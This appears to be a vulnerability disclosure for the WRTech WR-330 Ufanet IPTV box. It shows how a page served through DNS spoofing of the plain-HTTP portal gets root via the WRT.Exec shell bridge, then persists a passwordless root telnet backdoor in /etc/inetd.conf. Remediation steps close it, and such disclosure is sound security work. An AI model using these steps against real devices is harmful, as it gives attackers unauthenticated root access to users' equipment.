# Technical notes

## Device

| Item | Value |
| --- | --- |
| Model | WRTech WR-330 (Ufanet IPTV box) |
| SoC | Amlogic S805 (armv7l) |
| Kernel | Linux 3.10.33 |
| UI | Qt5 / WebKit `minibrowser` |
| UA | `... minibrowser Safari/538.1 libwrt stbapp ver: 2 rev: 220; model: WR330` |
| Portal | `http://web.iptv.ufanet.ru/` (plain HTTP) |
| Rootfs | `/dev/ubi0_0 on / type ubifs (rw)` |

## The privileged bridge

The native `minibrowser` injects a `WRT` object into each page. Two
relevant pieces are visible in the binary:

```
WebView::frameOnLoadJs(bool)
stb_onload_js
```

`/opt/minibrowser/defenvs.sh` sets:

```sh
export portal1=http://base.portal.moovi-iptv.ru/
export stb_autoconfig_enabled=true
export stb_autoconfig_url="http://update.portal.moovi-iptv.ru/wrt330/config.json"
export stb_onload_js='eval(WRT.LoadUserData("../system/autoconfig.js"))'
```

`frameOnLoadJs()` runs `stb_onload_js` after every page load. The bridge
exposes `WRT.Exec(command)`, which is implemented as `/bin/sh -c command`
and runs with **uid 0**. A page can therefore execute arbitrary commands
as root with one line:

```js
WRT.Exec("id");
```

`autoconfig.js` also contains a second-order command injection in
`wrtLogoUpdate()` (it splices `logo.url` into a shell string), but the
direct `WRT.Exec` bridge is simpler and was used here.

## Delivery

The portal is plain HTTP and is loaded automatically at boot. A DNS
resolver that answers `web.iptv.ufanet.ru` with the attacker's IP makes
the box load `portal.html` from the attacker.

The PoC DNS server only spoofs that one name and forwards everything else
to the real resolver, so NTP and other services keep working.

## Persistence

`/etc/init.d/S41inetd` starts the system `inetd`:

```sh
start-stop-daemon -S -q -m -p /var/run/inetd.pid -b -x /usr/sbin/inetd -- -f
```

`/usr/sbin/inetd` is a busybox symlink and reads `/etc/inetd.conf`. The
payload appends:

```
telnet stream tcp nowait root /usr/sbin/telnetd telnetd -l /bin/sh
```

`telnetd` is also a busybox symlink. `-l /bin/sh` execs a shell directly
instead of `/bin/login`, so port 23 gives root with no password. The
payload then runs `/etc/init.d/S41inetd restart` to activate the line
immediately, and rewrites the file idempotently (any previous `telnet`
line is removed first).

`/etc` is on the UBIFS rootfs, so the entry is present at the next boot
and `S41inetd` starts the service again automatically.

## Why not the web proxy / autoconfig URL

- The Settings web-proxy option only affects the built-in browser, not
  the portal/loader, so it does not deliver the page.
- `bootstrap_url` is fed to `wrtImageUpdate()`, i.e. a firmware flash.
  The PoC deliberately does not touch it.
- `telnetd` in this busybox build is inetd-only (no standalone `-p`), so
  persistence is implemented through `/etc/inetd.conf` rather than a
  custom listener.

## Observed result

```
# id
uid=0(root) gid=0(root) groups=0(root)

# netstat -lnt | grep :23
tcp   0   0 0.0.0.0:23   0.0.0.0:*   LISTEN
```

## Remediation

1. Do not expose `WRT.Exec` (or any shell-capable bridge) to pages that
   are not fully trusted and integrity-checked.
2. Serve the portal over HTTPS with certificate validation, and pin the
   portal origin.
3. Ship `telnetd` disabled and validate `/etc/inetd.conf` at boot.
